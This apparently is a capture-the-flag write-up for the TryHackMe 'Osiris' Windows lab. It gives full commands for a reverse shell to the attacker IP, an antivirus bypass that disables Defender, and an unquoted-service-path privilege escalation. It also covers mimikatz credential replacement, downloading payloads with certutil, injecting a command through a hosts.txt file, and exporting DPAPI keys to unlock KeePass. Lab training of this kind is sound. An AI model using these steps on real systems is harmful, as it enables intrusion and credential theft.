# TRYHCKME-OSIRIS
Full writeup for OSIRIS box on TRY HACK ME



***NOTE the TARGET IP and/or ATTACKER IP might change in my screenshots because I had to run through this thing multiple times to get it working***

---

I tried a few things to get a call-back to my attacker machine. In order to make sure that the target was running the uploaded .txt file, I
used the following steps to get a ping back.



*Set up an http server on Kali machine:*

<img width="948" height="85" alt="http-server" src="https://github.com/user-attachments/assets/47a4fc6e-acfd-415a-ad1a-158f0da60747" />


*Write up the RubberDucky script (called rev.txt):*


<img width="951" height="132" alt="rev" src="https://github.com/user-attachments/assets/51327ae4-33b9-45bc-a005-bcb98813e021" />


*Write up a powershell script to ping us (called hw.ps1):*      -- REMEMBER the  -Count 4  to stop the damn connection or it might run forever --


<img width="966" height="56" alt="hw-ps1" src="https://github.com/user-attachments/assets/67f153c4-4300-41ab-8ed3-2dffdd1b5204" />


*Set up tcpdump to listen (I killed the old port just to be safe):*


<img width="970" height="158" alt="tcpdump" src="https://github.com/user-attachments/assets/096eed3c-d558-4d6e-b64b-c0d1b5b96128" />


Now fire up the tftp server and insert the **Target IP** at the (to)  prompt:


<img width="950" height="131" alt="tftp" src="https://github.com/user-attachments/assets/0603be1a-64bb-4a71-a965-9e9fbd1118e6" />



As you can see in the tcpdump two screenshots above, we got a '-Connect' from the target!!



I tried to get a version of netcat onto the machine that would bypass the AV

I tried this trick:


1) Set up a pwncat-cs listener with the -m Windows flag:


<img width="946" height="99" alt="p-cat" src="https://github.com/user-attachments/assets/f82ff1f2-2290-4083-b773-66ce8198f519" />


2) Pack a version of nc64.exe using UPX (changed the name of nc64.exe pre-compiled binary from https://github.com/mt-code/netcat-windows to x.exe)


<img width="961" height="174" alt="upx-ucl" src="https://github.com/user-attachments/assets/0a3f0214-c323-48e1-ad13-d8a614d644fc" />



3) Upload the following v.txt file via the tftp server:

**NOTE: If you lose your shell and need to re-upload this file, you might need to change the name or it won't run**


<img width="954" height="207" alt="v txt" src="https://github.com/user-attachments/assets/55601d6a-6c42-4040-b3cc-b675cac3f58f" />



4) Push the v.txt file up through tftp and wait for a callback:


<img width="930" height="75" alt="tftp-2" src="https://github.com/user-attachments/assets/f5a04ed9-b610-4438-ae99-c4a6e4611a1e" />



5) BOOM!!


<img width="944" height="223" alt="pwncat-cs" src="https://github.com/user-attachments/assets/b40f1928-8c9f-42a9-818d-2b728bcf17cf" />



Let's enumerate the target a bit:

<img width="936" height="139" alt="enumerate user" src="https://github.com/user-attachments/assets/aa232d57-b707-4503-96d9-974112a84a3e" />

<img width="920" height="405" alt="enumerate" src="https://github.com/user-attachments/assets/b202e57f-d564-4fa7-8e87-8f0dfcda36b0" />

<img width="951" height="827" alt="enum-system" src="https://github.com/user-attachments/assets/1e07c498-b857-4262-86db-85f28611e407" />


---


Something strange is happening with my pwncat, need to use this command to view the entire 'dir' output:

cmd /c dir "C:\Users\alcrez\Desktop"



<img width="955" height="241" alt="dir" src="https://github.com/user-attachments/assets/84b08efb-eb54-40bc-812f-40a49cfa30ff" />



<img width="956" height="219" alt="VPN lnk" src="https://github.com/user-attachments/assets/4cef030f-79cd-490a-973a-aa6b1e05b598" />



The important part here is that  C:\script\update.vbs        WHAT IS THAT??


---


> cmd /c dir "C:\script"
> 
> cmd /c dir "C:\script"
> 
>  Volume in drive C has no label.
> 
>  Volume Serial Number is DEA7-4E33
>
>  Directory of C:\script
>
> 09/16/2020  12:18 PM    <DIR>          .
> 
> 09/16/2020  12:18 PM    <DIR>          ..
> 
> 09/16/2020  12:17 PM               279 copyprofile.cmd
> 
> 09/16/2020  11:47 AM                81 update.vbs
> 
>                2 File(s)            360 bytes
>               2 Dir(s)  36,805,541,888 bytes free


**Check our ACCESS**


> cacls *
> 
> C:\script\copyprofile.cmd BUILTIN\Administrators:(ID)F 
>                           NT AUTHORITY\SYSTEM:(ID)F 
>                           BUILTIN\Users:(ID)R 
>                           OSIRIS\scheduler:(ID)F 
>
> C:\script\update.vbs BUILTIN\Administrators:(ID)F 
>                      NT AUTHORITY\SYSTEM:(ID)F 
>                      BUILTIN\Users:(ID)R 
>                      OSIRIS\scheduler:(ID)F 


---

Let's look into some of these files:

(remote) alcrez@OSIRIS:C:\script$ type copyprofile.cmd


powershell -c "Invoke-WebRequest https://vpn.windcorp.thm/profile.zip -outfile c:\temp\profile.zip"
powershell Expand-Archive c:\temp\profile.zip -DestinationPath c:\temp\
powershell -c "copy-Item -Path 'C:\Temp\*' -Destination 'C:\Program Files\IVPN Client' -Recurse -force"


(remote) alcrez@OSIRIS:C:\script$ type update.vbs


Set shell = CreateObject("WScript.Shell")
shell.LogEvent 4, "Update VPN profile"




**This jumps out at me:  vpn.windcorp.thm**


---


<img width="954" height="950" alt="temp" src="https://github.com/user-attachments/assets/6b7cc61f-d279-48f9-afda-bb6706a44735" />


Let's look for unquoted service paths:



(remote) alcrez@OSIRIS:C:\Temp$ wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v


>Amazon SSM Agent                                AmazonSSMAgent         "C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe"
>
>AWS Lite Guest Agent                            AWSLiteAgent           "C:\Program Files\Amazon\XenTools\LiteAgent.exe"
>
>Ec2Config                                       Ec2Config              "C:\Program Files\Amazon\Ec2ConfigService\Ec2Config.exe"
>
>Microsoft Edge Update Service (edgeupdate)      edgeupdate             "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /svc
>
>IVPN Client                                     IVPN Client            C:\Program Files\IVPN Client\IVPN Service.exe
>
>nordvpn-service                                 nordvpn-service        C:\Program Files\NordVPN\nordvpn-service.exe
>
>SolarWinds TFTP Server                          SolarWinds TFTP Server "C:\Program Files (x86)\SolarWinds\TFTP Server\SolarWinds TFTP Server.exe"
>
>VMware Alias Manager and Ticket Service         VGAuthService          "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"
>
>VMware Tools                                    VMTools                "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"
>
>Microsoft Defender Antivirus Service            WinDefend              "C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2009.7-0\MsMpEng.exe"     


These are the two we are looking for:

IVPN Client

nordvpn-service


Let's see what our permissions are:


<img width="1088" height="716" alt="IVPN" src="https://github.com/user-attachments/assets/10d109ac-e07e-434e-916d-14e170a1d71c" />



We have a user named  'scheduler'  who has 'WRITE' access!!


<img width="1140" height="431" alt="nordvpn" src="https://github.com/user-attachments/assets/4f20fc80-ebf3-4aa7-b164-921588221560" />


---

So, it looks like we have to exploit the unquoted service path by placing a file in c:\temp  (where we have write access) and letting 'copyprofile-script' copy our file into c:\program files\IVPN


Run a test to find out:


(remote) alcrez@OSIRIS:C:\Temp$ echo "Test">mytest.txt


<img width="550" height="206" alt="mytest" src="https://github.com/user-attachments/assets/38fc22a0-ac6f-4d74-a434-ccca35b2ea50" />


Now, execute the vbscript and see what it does:


<img width="916" height="185" alt="vb-test" src="https://github.com/user-attachments/assets/fcd368b4-1c02-4339-912a-126f965219bd" />


Get-WMIObject -Class Win32_Service -Filter "Name='ivpn client'" | select-object *


>PSComputerName          : OSIRIS
>
>Name                    : IVPN Client
>
>Status                  : OK
>
>ExitCode                : 0
>
>DesktopInteract         : False
>
>ErrorControl            : Normal
>
>PathName                : C:\Program Files\IVPN Client\IVPN Service.exe
>
>ServiceType             : Own Process
>
>StartMode               : Auto
>
>__GENUS                 : 2
>
>__CLASS                 : Win32_Service
>
>__SUPERCLASS            : Win32_BaseService
>
>__DYNASTY               : CIM_ManagedSystemElement
>
>__RELPATH               : Win32_Service.Name="IVPN Client"
>
>__PROPERTY_COUNT        : 26
>
>__DERIVATION            : {Win32_BaseService, CIM_Service, CIM_LogicalElement, CIM_ManagedSystemElement}
>
>__SERVER                : OSIRIS
>
>__NAMESPACE             : root\cimv2
>
>__PATH                  : \\OSIRIS\root\cimv2:Win 32_Service.Name="IVPN Client"
>
>AcceptPause             : False
>
>AcceptStop              : True
>
>Caption                 : IVPN Client
>
>CheckPoint              : 0
>
>CreationClassName       : Win32_Service
>
>DelayedAutoStart        : False
>
>Description             :
>
>DisplayName             : IVPN Client
>
>InstallDate             :
>
>ProcessId               : 3608
>
>ServiceSpecificExitCode : 0
>
>Started                 : True
>
>StartName               : LocalSystem
>
>State                   : Running
>
>SystemCreationClassName : Win32_ComputerSystem
>
>SystemName              : OSIRIS
>
>TagId                   : 0
>
>WaitHint                : 0
>
>Scope                   : System.Management.ManagementScope
>
>Path                    : \\OSIRIS\root\cimv2:Win 32_Service.Name="IVPN Client"
>
>Options                 : System.Management.ObjectGetOptions
>
>ClassPath               : \\OSIRIS\root\cimv2:Win32_Service
>
>Properties              : {AcceptPause, AcceptStop, Caption, CheckPoint...}
>
>SystemProperties        : {__GENUS, __CLASS, __SUPERCLASS, __DYNASTY...}
>
>Qualifiers              : {dynamic, Locale, provider, UUID}


Ok, so we need to create a reverse exploit file called "ivpn.exe". AND it cant be Metasploit!!


---


UGH, all protections are on in Windows Defender.


<img width="1019" height="99" alt="tamper" src="https://github.com/user-attachments/assets/25e0d58b-d9eb-4069-a087-7bf73c666f7e" />


DAMN!!


We need to find a way around this. We can find it here: https://gist.github.com/tyranid/c65520160b61ec851e68811de3cd646d


---



We have to run the commands from above in two sections:


- 1) First

          $cmdline = '/C sc.exe config windefend start= disabled && sc.exe sdset windefend D:(D;;GA;;;WD)(D;;GA;;;OW)'  
          $a = New-ScheduledTaskAction -Execute "cmd.exe" -Argument $cmdline  
          Register-ScheduledTask -TaskName 'hype' -Action $a  

- 2) Second

          Modify this repo:  https://github.com/mattymcfatty/unquotedPoC
          Change the following line (inside the file  SimpleService.Designer.cs)
     
- **From this:**

          startInfo.Arguments = "/C net user mattymcfatty Really1337! /add && net localgroup administrators mattymcfatty /add";

-    **To this:**

         startInfo.Arguments = "c:\\windows\\temp\\x.exe 10.13.45.227 31338 -e cmd";


- Compile it on a FLARE/Windows 10 VM with:

      & 'C:\Program Files (x86)\Microsoft Visual Studio\2019\BuildTools\MSBuild\Current\Bin\MSBuild.exe' 'Z:\unquotedPoC\SimpleWindowsService1.csproj' /t:Build /p:Configuration=Release /p:AssemblyName=IVPN Service.exe

*(you might need to rename the file)*
**(Also, you might need to make sure that you have a NEW FLARE/Windows 10 VM, and update the '<TargetFrameworkVersion>v4.0</TargetFrameworkVersion>', etc.,  from v4.0 to v4.8. That's the only way I could get it to work. )**


---


- A) Upload the file to the c:\temp directory, start a listener on 31338, and run the update.vbs script from  c:\script


        Invoke-WebRequest 'http://10.13.45.227/ivpn.exe' -outfile 'c:\temp\ivpn.exe'  

- **MAKE SURE YOU HAVE A COPY OF nc64.exe (or x.exe as I called it) in the c:/temp directory**

        Invoke-WebRequest 'http://10.13.45.227/x.exe' -outfile 'c:\temp\x.exe'


- B) Get the IVPN service status

        powershell -c "Get-Service -Name 'IVPN*' "

- C) STOP the IVPN service

        powershell -c "Stop-Service -Name 'IVPN*' "

- D) Check that it is STOPPED:

        powershell -c "Get-Service -Name 'IVPN*' "


- E) Finally, run the 'update.vbs' script

        cscript C:\script\update.vbs

- F)  Wait for a minute or two and check to make sure the file was 'updated' into the directory

         cmd /c dir "C:\Program Files\ivpn client\" | findstr "ivpn.exe"

---


- NOW, RESTART the service:

        **powershell -c "Restart-Service -Name 'IVPN*' "**

- CHECK IT

        **powershell -c "Get-Service -Name 'IVPN*' "**


<img width="931" height="289" alt="nt-authority" src="https://github.com/user-attachments/assets/73967973-f5e7-4ed9-9a19-66861fc0dd2d" />


Upgrade our shell:

- **Must change ConPtyShell.exe to c.exe to avoid detection**

        Invoke-WebRequest 'http://10.13.45.227/c.exe' -outfile 'c:\temp\c.exe'

- Start yet another listener in Kali:      (**<-- Can't use rlwrap, don't need it as all it's functionality is included in ConPtyShell**)

        stty raw -echo; (stty size; cat) | nc -lvnp 19001
         listening on [any] 19001 ...


- PS C:\Temp> .\c.exe 10.13.45.227 19001

- PS C:\Temp> whoami
          nt authority\system


---

Now that we are NT AUTHORITY\SYSTEM we can run our previously created 'task'  as  "NT Service\TrustedInstaller"


**SWITCH to powershell before running the commands below**


`
$svc = New-Object -ComObject 'Schedule.Service'
$svc.Connect()
$user = 'NT SERVICE\TrustedInstaller'
$folder = $svc.GetFolder('\')
$task = $folder.GetTask('hype')
$task.RunEx($null, 0, 0, $user)
`


<img width="738" height="498" alt="scheduled-service" src="https://github.com/user-attachments/assets/f9eaba94-f69a-4151-bc50-7d738137542a" />


Then **RESTART** the system with this command 


Exit the ConPtyShell and we drop back down to our rlwrap shell, then...


shutdown /r /t 0


Quickly exit out of this shell, restart the listener and wait for the service to call back again:


<img width="688" height="409" alt="restart" src="https://github.com/user-attachments/assets/6274cc56-af2f-4b99-a986-81a6b24291c5" />


---


Start up our listener again and run c.exe again:


stty raw -echo; (stty size; cat) | nc -lvnp 19001
listening on [any] 19001 ...


- PS C:\Temp> .\c.exe 10.13.45.227 19001


 - PS C:\Temp> whoami
          nt authority\system

---


Now check to see if Defender is running:

get-process -name "msmpeng"



<img width="1000" height="161" alt="msmpeng" src="https://github.com/user-attachments/assets/c3aba179-dcca-474d-a0dc-13426b87fc16" />


Errors out, so all good!!


---


BOOM!! Second Flag is on Charlotte's Desktop!!


- PS C:\Users\chajoh\Desktop> type Flag2.txt

THM{???}


---

Look around and in /Documents we find a 'keepass' database


<img width="791" height="178" alt="documents" src="https://github.com/user-attachments/assets/af480758-007b-4175-982c-c281d5b90bc5" />


Look in AppData


<img width="719" height="195" alt="keepass-xml" src="https://github.com/user-attachments/assets/cb35416b-72d7-4428-b7ec-0ad519c6578f" />


We can see that there is also a 'ProtectedUserKey.bin' file. There must be some sort of protection in place. Examine xml file.


<DatabasePath>..\..\Users\chajoh\Documents\Database.kdbx</DatabasePath>
<UserAccount>true</UserAccount>


---

So, we need to become USER chajoh. Use **MIMIKATZ** to extract the hash and see what we can do from there:


(**DO THIS FROM PWNCAT!! OTHERWISE OUR CONPTYSHELL WILL BREAK**)


Invoke-WebRequest 'http://10.13.45.227/mimikatz.exe' -outfile 'c:\temp\mimikatz.exe'


<img width="1080" height="617" alt="mimi" src="https://github.com/user-attachments/assets/07a1b304-0ceb-47f1-9d06-74c5974aa978" />


RID       : 00000465 (1125)
User      : WINDCORP\chajoh
MsCacheV2 : f52542bb7f50df1b7bb0fd0ef1778781

RID       : 0000168a (5770)
User      : WINDCORP\shelweb
MsCacheV2 : c5e541582794b0a92f813ec250f3a3a6

RID       : 00000573 (1395)
User      : WINDCORP\alcrez
MsCacheV2 : d314d29973862ad7d8166ba7999cbf2d


WE can't crack these, so let's just try to replace the password of chajoh using mimikatz!!


---

lsadump::cache /user:chajoh /password:NewPassword123# /kiwi
> User cache replace mode !
  * user     : chajoh
  * password : Password!123
  * ntlm     : bce4433c7aafc0dbafcc69883f050a15
...snip


RID       : 00000465 (1125)
User      : WINDCORP\chajoh
MsCacheV2 : f52542bb7f50df1b7bb0fd0ef1778781
> User cache replace mode (2)!
  MsCacheV2 : 86a66df1819bfbecb0479e12935d41f7
  Checksum  : c8cb3eeabe9268d1dabcdcf12a081317
> OK!
...snip 


BOOM!!!    (**NOTE** We will need that NTLM hash later!)


---


Next, we need to ENABLE  RDP Service  and also DISABLE  Network Level Authentication (NLA).  This involves:


- 1) Adding a registry key that activates RDP

       reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d "0" /f


- 2) Disable NLA

     reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-TCP" /v UserAuthentication /t REG_DWORD /d "0" /f

- 3) Set Security to OFF  (Optional)

    reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d "0" /f


- 4) Add 'everyone' to RDP, turn off the firewall

      net localgroup "Remote Desktop Users" Everyone /Add

      netsh advfirewall set allprofiles state off


<img width="1277" height="394" alt="add-user" src="https://github.com/user-attachments/assets/51bfe577-ddda-486f-a6c8-acb81b2cf8df" />


---

This is the freakin' crazy part. We have to go back and pwn the Domain Controller for WindCorp called 'RA' on TRYHACKME.  Ugh! (Don't worry it's not actually that hard)


username:           buse
password:           uzunLM+3131


evil-winrm -u buse -p uzunLM+3131 -i windcorp.thm       

**(NOTE: it is better to use the actual IP here, instead of windcorp.thm, if you don't want to change your /etc/hosts back and forth)**
**(REMEMBER, we are attacking RA here so the IP will be different from OSIRIS)**



<img width="935" height="206" alt="evil-buse" src="https://github.com/user-attachments/assets/e2d0b154-fa99-442c-aa55-ba17baf4ff8d" />



We need to get on using evil-winrm as buse, change user brittanyrc password with:

net user brittanycr hello123#


Create a hosts.txt file on our machine with:


printf "127.0.0.1; net localgroup Administrators quill /add; rem\n" > hosts.txt


After that, create a quill user (as buse) with:       

net user quill "hello123#" /add
net localgroup "Remote Management Users" quill /add



<img width="882" height="88" alt="netuser" src="https://github.com/user-attachments/assets/19914b71-c32a-439d-aa91-c13332b2c48d" />



Upload with smbclient:


smbclient //windcorp.thm/Users -U brittanycr
Password for [WORKGROUP\brittanycr]:

cd brittanycr

smb: \brittanycr\> put hosts.txt
putting file hosts.txt as \brittanycr\hosts.txt (0.2 kB/s) (average 0.2 kB/s)


Now evil-winrm back in as our new elevated user, upload mimikatz.exe, and grab the backup keys

---

**Set up a listener on port 443 in a separate terminal**


We need to get a separate shell by uploading nc64.exe (or x.exe in my case) and running:


*Evil-WinRM* PS C:\Users\quill\Documents> ./x.exe 10.13.45.227 443 -e cmd


Then get mimikatz.exe (as mimi.exe) onto the target and run it:


C:\Users\quill>certutil -urlcache -split -f "http://10.13.45.227/mimikatz.exe" "C:\Users\quill\mimi.exe"

mimikatz # lsadump::backupkeys /system:localhost /export

 Current prefered key:       {07ea03b4-3b28-4270-8862-0bc66dacef1a}
 RSA key
 Provider name : Microsoft Strong Cryptographic Provider
 Unique name   :
 Implementation: CRYPT_IMPL_SOFTWARE ;
 Algorithm      : CALG_RSA_KEYX
 Key size       : 2048 (0x00000800)
 Key permissions: 0000003f ( CRYPT_ENCRYPT ; CRYPT_DECRYPT ; CRYPT_EXPORT ; CRYPT_READ ; CRYPT_WRITE ; CRYPT_MAC ; )
 Exportable key : YES
 Private export : OK - 'ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.keyx.rsa.pvk'
 PFX container  : OK - 'ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.pfx'
 Export         : OK - 'ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.der'

 Compatibility prefered key: {887f3d05-3f50-4a1d-88c0-9a4b27e913c8}
  * Legacy key
92ce4fd5a55d6d7742135d325b09fd68aa0ad796fcc6eb2636663cec51a6b8fe
2a8933f4a98f7f97c303495d6579f83bd3678c65f9ffa28eca94e1d7f674bd33
90247312bf23dc6cd1ca1e1202748742dd0e80a48fb5579f5eeb4f461197f770
2033abcde34ca01f22cc5326089c1b14fbe95ef4431eabb475f7d910a53a18f9
11f0773bd40cf5382fdb0ea5c9e6fb12ad109fbd2195b71123ffc6bebd98ccfb
6034895425694257da9679081b9bc74aa0eeeaf68ace38df4bd26cf4d4100b6c
cf23bf6aef814bfcb824674b92fab623736d4f3187cbad2d0be6c893f191c8ea
eeec95d2cbe0a3149813bd02532a9f0f1f951755a7137060ffad541446333057

Export         : OK - 'ntds_legacy_0_887f3d05-3f50-4a1d-88c0-9a4b27e913c8.key'


---

**Now we need to download all those ntds files**


I opened a separate evil-winrm session to grab the files in case something went wrong with the download:

<img width="948" height="391" alt="ntds-download" src="https://github.com/user-attachments/assets/c7d95ab7-9ab5-4a68-a132-c3c86e899753" />


---

We can now upload the ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.pfx file (name changed to DMK2.pfx below) AND two important CQure files to the target:



CQMasterKeyAD.exe
CQDPAPIBlobSearcher.exe



If we try to login via RDP we can't because the database is protected by DPAPI (Data Protection API).We might be logged on, but we don’t have the proper masterkey.
Masterkeys in DPAPI are encrypted using the user’s password. As we have forced another password on the user, we can no longer unlock the masterkey.


With everything we have however, we can use CQDPAPIBlobSearcher to find the Keepass Masterkey.


---


- Now we can use the ntlm hash above to make a NEW KeePass  MASTERKEY, but we need to first change the hardcoded passphrase in the pfx file from 'mimikatz' to 'cqure'
        cp 'ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.pfx' DMK.pfx
        openssl pkcs12 -in DMK.pfx -out temp.pem -nodes

- Enter Import Password: mimikatz
      openssl pkcs12 -export -out DMK2.pfx -in temp.pem

- Enter Export Password:              cqure
Verifying - Enter Export Password:  cqure


---


- Put CQDPAPIBlobSearcher.exe on the target and run it:

(**DO this from PWNCAT or your RLWRAPPED NC CONNECTION!! OTHERWISE OUR CONPTYSHELL WILL BREAK. Must place these files in temp first**)

      Invoke-WebRequest 'http://10.13.45.227/CQDPAPIBlobSearcher.exe' -outfile 'c:\temp\blobsearch.exe'
      Invoke-WebRequest 'http://10.13.45.227/DMK2.pfx' -outfile 'c:\temp\DMK2.pfx'
      Invoke-WebRequest 'http://10.13.45.227/ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.der' -outfile 'c:  \temp\ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.der'
      Invoke-WebRequest 'http://10.13.45.227/ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.keyx.rsa.pvk' -outfile 'c:\temp\ntds_capi_0_07ea03b4-3b28-4270-8862-0bc66dacef1a.keyx.rsa.pvk'
      Invoke-WebRequest 'http://10.13.45.227/ntds_legacy_0_887f3d05-3f50-4a1d-88c0-9a4b27e913c8.key' -outfile 'c:\temp\ntds_legacy_0_887f3d05-3f50-4a1d-88c0-9a4b27e913c8.key'


- Move to c:\users\chajoh\Desktop  and  copy all files 

      Set-Content -Path 'C:\Users\chajoh\Desktop\runblob.cmd' -Value '"C:\Users\chajoh\Desktop\blobsearch.exe" /d "C:\Users\chajoh\AppData\Roaming" /r /o "C:\Users\chajoh\Desktop" > "C:\Users\chajoh\Desktop\blobsearch.out" 2>&1'
      type "C:\Users\chajoh\Desktop\blobsearch.out"
      rm "C:\Users\chajoh\Desktop\blobsearch.out"



( THIS CAUSES ERRORS AND HANGS MY SHELL FOR SOME REASON ----->       .\blobsearch.exe /d c:\users\chajoh\appdata\roaming\ /r /o c:\users\chajoh\Desktop )


- **Use this to search for the file as it is hidden:**

      Get-ChildItem -Force -File 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125' | Format-Table Name,Length,Attributes,LastWriteTime
      Copy-Item 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa' 'C:\Users\chajoh\Desktop\a773eede-71b6-4d66-b4b8-437e01749caa' -Force
      Get-ChildItem -Force 'C:\Users\chajoh\Desktop' | Format-Table Name


It gives us what we need:  a773eede-71b6-4d66-b4b8-437e01749caa


<img width="1902" height="849" alt="blobsearch" src="https://github.com/user-attachments/assets/6548cdec-059f-4843-932a-41c3ed148e6b" />


---


- Put CQMasterKeyAD.exe on the machine (**MUST BE THIS VERSION OR IT WON'T WORK   https://github.com/xsxz/CQTools  (CQTools from 2024))**

(**DO THIS FROM PWNCAT!! OTHERWISE OUR CONPTYSHELL WILL BREAK**)
      Invoke-WebRequest 'http://10.13.45.227/CQMasterKeyAD.exe' -outfile 'c:\temp\CQMasterKeyAD.exe'


- Now we can re-encrypt the KeePass masterkey on the target:

      ./CQMasterKeyAD.exe /file "c:\users\chajoh\appdata\roaming\microsoft\protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa" /pfx C:\Users\chajoh\Desktop\DMK2.pfx /newhash bce4433c7aafc0dbafcc69883f050a15

**IF you get the following OUPUT you will need to upgrade your CQTools to the 2024 Versions**

<img width="1755" height="65" alt="masterkey" src="https://github.com/user-attachments/assets/bdcf91e7-1c3f-4d99-9b84-c6353a494657" />


- PS C:\users\chajoh\desktop>
  
  ./CQMasterKeyAD.exe /file "c:\users\chajoh\appdata\roaming\microsoft\protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa" /pfx C:\Users\chajoh\Desktop\DMK2.pfx /newhash bce4433c7aafc0dbafcc69883f050a15
New masterkey file successfully written to: c:\users\chajoh\appdata\roaming\microsoft\protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa.admodified
Now swap the old masterkey file with the new one and set the system and hidden attributes, see example:
attrib "c:\users\chajoh\appdata\roaming\microsoft\protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa" +S +H


---

- Next:
  
  Copy-Item 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa' 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa.bak' -Force
  
  Move-Item -Path 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa.admodified' -Destination 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa' -Force



- **DON'T FORGET TO CHANGE THE ATTRIBUTES**
  
  attrib "c:\users\chajoh\appdata\roaming\microsoft\protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa" +S +H

- **THE FILE WILL BECOME 'HIDDEN' after that so we must use this to view the directory:**
  
  Get-ChildItem -Force 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125' | Format-Table Name,Attributes,Length,LastWriteTime
  

- Make sure the hashes differ:

  Get-FileHash 'C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa','C:\Users\chajoh\AppData\Roaming\Microsoft\Protect\S-1-5-21-555431066-3599073733-176599750-1125\a773eede-71b6-4d66-b4b8-437e01749caa.bak' -Algorithm SHA256

                           
SHA256          156338113A0DCCEF23109327DAF1EC2A0A9D76155D970D5C190AC4C8961AD1F0       C:\Users\chajoh\AppData\Roami...

SHA256          9EAC62081C45DDC786276AEDC2AC33FC5B3BFBBA595AF10704EF377E266E98A8       C:\Users\chajoh\AppData\Roami...



**AND DON'T  forget to logoff from our user**


<img width="1159" height="118" alt="logoff" src="https://github.com/user-attachments/assets/5f42394f-80f1-4353-ab1b-0b35df7cfc89" />


Then RDP in as user:chajoh  and  password:NewPassword123#


- **IF YOU GET HERE AND LOG INTO THE RDP AND CAN'T GET THE PASSWORD. USE THE OPEN RDP CONNECTION!! MAKE SURE TO CLICK 'RESTART' *INSIDE* THE RDP SESSION TO RESET EVERYTHING ON OUR KALI MACHINE!!!**

  xfreerdp3 /v:10.201.126.213 /u:WINDCORP\\chajoh /p:'NewPassword123#' /cert:ignore /sec:rdp +clipboard /dynamic-resolution
  xfreerdp3 /v:10.201.126.213 /u:WINDCORP\\chajoh /p:'NewPassword123#' /cert:ignore /sec:rdp +clipboard /dynamic-resolution +old-license /client-build-number:7601
  rdesktop -u WINDCORP\\chajoh -p 'NewPassword123#' -g 1024x768 -a 16 -4 -0 -x m -E -r clipboard:off -r sound:off


***NOTE:  I couldn't get freakin' RDP to work on my Kali box for some reason. If you have the same problem, just use a Windows/FLARE-VM to RDP in***

- Set this up and it will speed up logging in, if you have to do it multiple times:
  
  *Define the remote computer*
  
  $RemoteComputer = "YourRemoteComputerNameOrIP"

  *Get credentials securely*

   $Credential = Get-Credential -UserName "YourDomain\YourUsername"

  *Cache credentials for RDP*

   cmdkey.exe /generic:"TERMSRV/$RemoteComputer" /user:$Credential.UserName /pass:$Credential.GetNetworkCredential().Password

  *Initiate RDP connection*

   mstsc.exe /v:$RemoteComputer


Log on and grab the final flag by clicking on the Database.kdbx file. Then, 'edit entry' the Bitcoin wallet!! You will see an obfuscated 'Password' box, just click the three dots on the right to view flag!!

---

***BTW, the other writeups don't explicitly mention that ONCE you log on as WINDCORP/chajoh, password: NewPassword123#, you will click on the Database.kdbx and it will STILL BRING UP THAT DAMN
                'ENTER MASTER KEY'  pop-up!?!? Make sure to just click 'OK' and you will AUTOMATICALLY use your profile stored creds (?) and the wallet file manager comes up!!***


I wasted several reboots, and actually ran through the whole box multiple times, before figuring this out!? (Face-palm! Haha :)

---
